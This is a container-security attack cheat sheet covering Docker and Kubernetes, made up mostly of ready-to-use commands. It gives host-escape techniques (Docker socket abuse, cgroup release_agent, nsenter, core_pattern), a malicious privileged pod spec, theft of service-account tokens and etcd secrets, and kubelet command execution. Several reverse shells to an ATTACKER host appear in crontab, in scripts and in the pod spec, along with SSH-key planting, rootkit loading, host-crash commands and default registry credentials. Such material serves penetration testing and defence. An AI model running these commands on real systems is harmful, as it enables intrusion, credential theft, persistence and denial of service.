# Container Security

## Summary

Container security encompasses attacks against Docker, Kubernetes, and container orchestration platforms. Containers often run with excessive privileges, expose internal services, and contain hardcoded secrets — making them high-value targets for lateral movement and privilege escalation.

## Tools

| Tool | Description |
|------|-------------|
| deepce | Docker enumeration and escape tool |
| CDK | Container penetration toolkit — escape, exploit, recon |
| PEIRATES | Kubernetes penetration testing tool |
| kubeaudit | Kubernetes security auditing |
| kube-hunter | Kubernetes cluster penetration testing |
| trivy | Container image vulnerability scanner |
| grype | Container image vulnerability scanner |
| dive | Analyze Docker image layers for secrets |
| kubectl | Kubernetes CLI |
| crictl | CRI-compatible container runtime CLI |
| botb | Break out the Box — container escape tool |

---

## Docker Attacks

### Exposed Docker Socket (`/var/run/docker.sock`)

The Docker socket gives full control over the Docker daemon — equivalent to root on the host.

```bash
# Check if Docker socket is accessible
ls -la /var/run/docker.sock
curl -s --unix-socket /var/run/docker.sock http://localhost/version

# List containers
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | python3 -m json.tool

# List images
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json

# Create a container mounting the host filesystem
curl -s -X POST --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh","-c","cat /host/etc/shadow"],"Binds":["/:/host"],"Privileged":true}' \
  http://localhost/containers/create

# Start the container
curl -s -X POST --unix-socket /var/run/docker.sock http://localhost/containers/CONTAINER_ID/start

# If Docker CLI is available
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host /bin/bash
```

### Mounted Docker Socket Inside Container

```bash
# Verify socket mount
find / -name "docker.sock" 2>/dev/null
ls -la /var/run/docker.sock

# Escape to host via new privileged container
docker run -it --privileged --pid=host --net=host -v /:/host alpine chroot /host bash

# Write SSH key to host
docker run -v /:/host alpine sh -c 'echo "ssh-rsa AAAA..." >> /host/root/.ssh/authorized_keys'

# Add reverse shell to host crontab
docker run -v /:/host alpine sh -c 'echo "* * * * * root bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> /host/etc/crontab'
```

### Docker API Exposed (TCP 2375/2376)

```bash
# Check for exposed Docker API
nmap -p 2375,2376 TARGET_IP
curl http://TARGET_IP:2375/version
curl http://TARGET_IP:2375/containers/json

# Remote code execution via Docker API
docker -H tcp://TARGET_IP:2375 run -it --privileged -v /:/host alpine chroot /host bash

# List secrets in running containers
docker -H tcp://TARGET_IP:2375 inspect CONTAINER_ID | grep -i -A5 "env"
```

### Privileged Container Escape

```bash
# Check if running in privileged mode
cat /proc/1/status | grep -i cap
# CapEff: 000001ffffffffff = all capabilities = privileged

# Method 1: Mount host filesystem via device
fdisk -l  # Find host disk
mkdir /mnt/host
mount /dev/sda1 /mnt/host
chroot /mnt/host bash

# Method 2: nsenter to host PID namespace
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash

# Method 3: cgroup escape (CVE-2022-0492 style)
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/release_agent
echo '#!/bin/bash' > /cmd
echo "bash -i >& /dev/tcp/ATTACKER/4444 0>&1" >> /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
```

### Capability Abuse

```bash
# Check current capabilities
capsh --print
cat /proc/self/status | grep Cap

# Decode capabilities
capsh --decode=00000000a80425fb

# CAP_SYS_ADMIN — mount host filesystem
mount /dev/sda1 /mnt
chroot /mnt bash

# CAP_SYS_PTRACE — inject into host process
# Find a host process (PID 1 visible from --pid=host)
nsenter --target 1 --mount --uts --ipc --net --pid bash

# CAP_DAC_READ_SEARCH — read any file
# Use open_by_handle_at to read host files (shocker exploit concept)

# CAP_NET_ADMIN — sniff traffic, ARP spoof
tcpdump -i eth0

# CAP_SYS_MODULE — load kernel module
insmod /path/to/rootkit.ko
```

### Sensitive Mounts

```bash
# Check dangerous mounts
mount | grep -E "(docker.sock|proc|sys)"
findmnt

# /proc/sysrq-trigger — crash the host (DoS)
echo b > /proc/sysrq-trigger  # Immediate reboot
echo c > /proc/sysrq-trigger  # Crash (kernel panic)

# /proc/keys — read kernel keyring
cat /proc/keys

# /sys/kernel/security — access host security modules
ls /sys/kernel/security/

# Check for host PID namespace
ls /proc/1/root/  # If accessible, can read host files
cat /proc/1/environ  # Host PID 1 environment variables
```

---

## Kubernetes Attacks

### Exposed API Server

```bash
# Unauthenticated access check
curl -k https://TARGET_IP:6443/api
curl -k https://TARGET_IP:6443/api/v1/namespaces
curl -k https://TARGET_IP:6443/api/v1/pods
curl -k https://TARGET_IP:6443/version

# Common ports: 6443 (API server), 8443, 443, 8080 (insecure)

# Check for anonymous auth
curl -k https://TARGET_IP:6443/api/v1/namespaces/default/pods

# Enumerate with kubectl
kubectl --server=https://TARGET_IP:6443 --insecure-skip-tls-verify=true get pods
kubectl --server=https://TARGET_IP:6443 --token=TOKEN get pods --all-namespaces
```

### Service Account Token Theft (from Pod)

```bash
# Default token location in every pod
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/ca.crt
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace

# Use the token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER="https://kubernetes.default.svc"

# Check permissions
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/apis/rbac.authorization.k8s.io/v1/clusterroles

# Can we create pods? (escape vector)
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/default/pods -X POST \
  -H "Content-Type: application/json" -d @pod.json

# kubectl with token
kubectl --token=$TOKEN --server=$APISERVER --insecure-skip-tls-verify auth can-i --list
kubectl --token=$TOKEN --server=$APISERVER --insecure-skip-tls-verify get secrets --all-namespaces
```

### RBAC Misconfiguration

```bash
# Check what current service account can do
kubectl auth can-i --list
kubectl auth can-i create pods
kubectl auth can-i get secrets
kubectl auth can-i '*' '*'  # Cluster admin check

# Escalation: create pod with hostPID/hostNetwork
# If we can create pods but not get secrets:
# Create a pod that mounts the node filesystem
```

```yaml
# Malicious pod spec — escape to node
apiVersion: v1
kind: Pod
metadata:
  name: pwned
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: pwned
    image: alpine
    command: ["/bin/sh", "-c", "nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-root
  volumes:
  - name: host-root
    hostPath:
      path: /
      type: Directory
```

### etcd Exposure

```bash
# Default port: 2379
# Check if etcd is exposed
curl -k https://TARGET_IP:2379/version
curl -k https://TARGET_IP:2379/v2/keys/

# Extract secrets from etcd
etcdctl --endpoints=https://TARGET_IP:2379 --insecure-skip-tls-verify get / --prefix --keys-only
etcdctl --endpoints=https://TARGET_IP:2379 --insecure-skip-tls-verify get /registry/secrets --prefix

# Decode Kubernetes secrets from etcd
etcdctl --endpoints=https://TARGET_IP:2379 --insecure-skip-tls-verify get /registry/secrets/default/SECRET_NAME
```

### Kubelet API

```bash
# Default ports: 10250 (authenticated), 10255 (read-only, deprecated)

# Read-only API
curl http://TARGET_IP:10255/pods
curl http://TARGET_IP:10255/metrics

# Authenticated kubelet API — execute commands in pods
curl -sk https://TARGET_IP:10250/pods
curl -sk https://TARGET_IP:10250/runningpods

# Execute command in a pod via kubelet
curl -sk https://TARGET_IP:10250/run/NAMESPACE/POD_NAME/CONTAINER_NAME \
  -d "cmd=id"

# Get a shell
curl -sk https://TARGET_IP:10250/exec/NAMESPACE/POD_NAME/CONTAINER_NAME \
  -d 'command=bash&command=-i&input=1&output=1&tty=1' \
  -H "Upgrade: websocket" -H "Connection: Upgrade"
```

### Secrets in Environment Variables

```bash
# Inside a pod — check all env vars
env | grep -iE "(key|token|secret|password|api|credential|auth)"
printenv

# Check other pods' env vars (if admin)
kubectl get pods -o jsonpath='{range .items[*]}{.metadata.name}{"\n"}{range .spec.containers[*]}{.env}{"\n"}{end}{end}'

# Get all secrets
kubectl get secrets --all-namespaces -o json
kubectl get secret SECRET_NAME -o jsonpath='{.data}' | base64 -d
```

---

## Container Escape Techniques

### cgroup Escape (notify_on_release)

```bash
# Requires: CAP_SYS_ADMIN or writable cgroup filesystem
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/w
echo 1 > $d/w/notify_on_release
t=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
touch /o
echo $t/c > $d/release_agent
printf '#!/bin/sh\nid > '$t'/o' > /c
chmod +x /c
sh -c "echo 0 > $d/w/cgroup.procs"
sleep 1
cat /o
```

### nsenter Escape

```bash
# Requires: hostPID and CAP_SYS_ADMIN/SYS_PTRACE
# Enter the host's namespaces via PID 1
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/bash
```

### core_pattern Escape

```bash
# Write to /proc/sys/kernel/core_pattern (requires privilege)
echo "|/path/on/host/payload.sh" > /proc/sys/kernel/core_pattern
# Trigger a core dump
sleep 100 &
kill -SIGSEGV $!
```

### release_agent Escape (runc CVE-2019-5736)

```bash
# Overwrite the host runc binary from within a container
# This was patched but old versions remain exploitable
# Concept: replace /proc/self/exe (runc) during container exec
```

---

## Image Security

### Finding Secrets in Images

```bash
# Analyze image layers
dive IMAGE_NAME

# Extract image filesystem
docker save IMAGE_NAME -o image.tar
mkdir image_extracted && tar -xf image.tar -C image_extracted
# Inspect each layer
for layer in image_extracted/*/layer.tar; do tar -tf "$layer" | grep -iE "(key|password|secret|config|env|credential)"; done

# Scan for secrets
trivy image IMAGE_NAME
grype IMAGE_NAME

# Check image history for leaked build args
docker history IMAGE_NAME --no-trunc
docker inspect IMAGE_NAME | grep -A10 "Env"
```

### Trojanized Images

```bash
# Check image source and signatures
docker trust inspect IMAGE_NAME
cosign verify IMAGE_NAME

# Common attack vectors:
# - Typosquatting: nginx vs ngingx, python vs pythom
# - Backdoored popular images on public registries
# - Cryptominers in base images
# - Reverse shells in entrypoint scripts
```

### Container Registry Attacks

```bash
# Check for unauthenticated registry access
curl http://TARGET_IP:5000/v2/_catalog
curl http://TARGET_IP:5000/v2/IMAGE_NAME/tags/list
curl http://TARGET_IP:5000/v2/IMAGE_NAME/manifests/latest

# Pull from unauthenticated registry
docker pull TARGET_IP:5000/IMAGE_NAME:TAG

# Push malicious image (if write access)
docker tag malicious_image TARGET_IP:5000/IMAGE_NAME:latest
docker push TARGET_IP:5000/IMAGE_NAME:latest

# Harbor registry default creds: admin/Harbor12345
# Nexus: admin/admin123
# GitLab registry: tied to GitLab auth
```

---

## Helm Chart Exploitation

```bash
# Find Helm releases
helm list --all-namespaces

# Get release values (may contain secrets)
helm get values RELEASE_NAME -n NAMESPACE
helm get values RELEASE_NAME -n NAMESPACE --all

# Get the full manifest
helm get manifest RELEASE_NAME -n NAMESPACE

# Check for Tiller (Helm v2, unauthenticated gRPC on 44134)
nmap -p 44134 TARGET_IP
curl http://TARGET_IP:44134

# Helm v2 Tiller exploitation
helm --host TARGET_IP:44134 version
helm --host TARGET_IP:44134 install --name pwned ./malicious-chart
```

---

## Post-Exploitation in Containers

```bash
# Determine container runtime
cat /proc/1/cgroup
ls /.dockerenv && echo "Docker"
cat /proc/1/environ | tr '\0' '\n' | grep KUBERNETES && echo "Kubernetes"

# Enumerate from inside container
hostname
ip addr
cat /etc/resolv.conf  # DNS reveals cluster domain
env | sort
mount
df -h
cat /proc/self/status | grep Cap
ls -la /var/run/secrets/

# Network scanning from container
# Kubernetes service CIDR is often 10.96.0.0/12
# Pod CIDR is often 10.244.0.0/16
for i in $(seq 1 254); do (ping -c 1 -W 1 10.96.0.$i &); done 2>/dev/null
```

---

## References

- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Methodology%20and%20Resources/Container
- https://github.com/stealthcopter/deepce
- https://github.com/cdk-team/CDK
- https://github.com/inguardians/peirates
- https://attack.mitre.org/matrices/enterprise/containers/
- https://kubernetes.io/docs/reference/access-authn-authz/rbac/
- https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-security
- https://book.hacktricks.xyz/cloud-security/pentesting-kubernetes
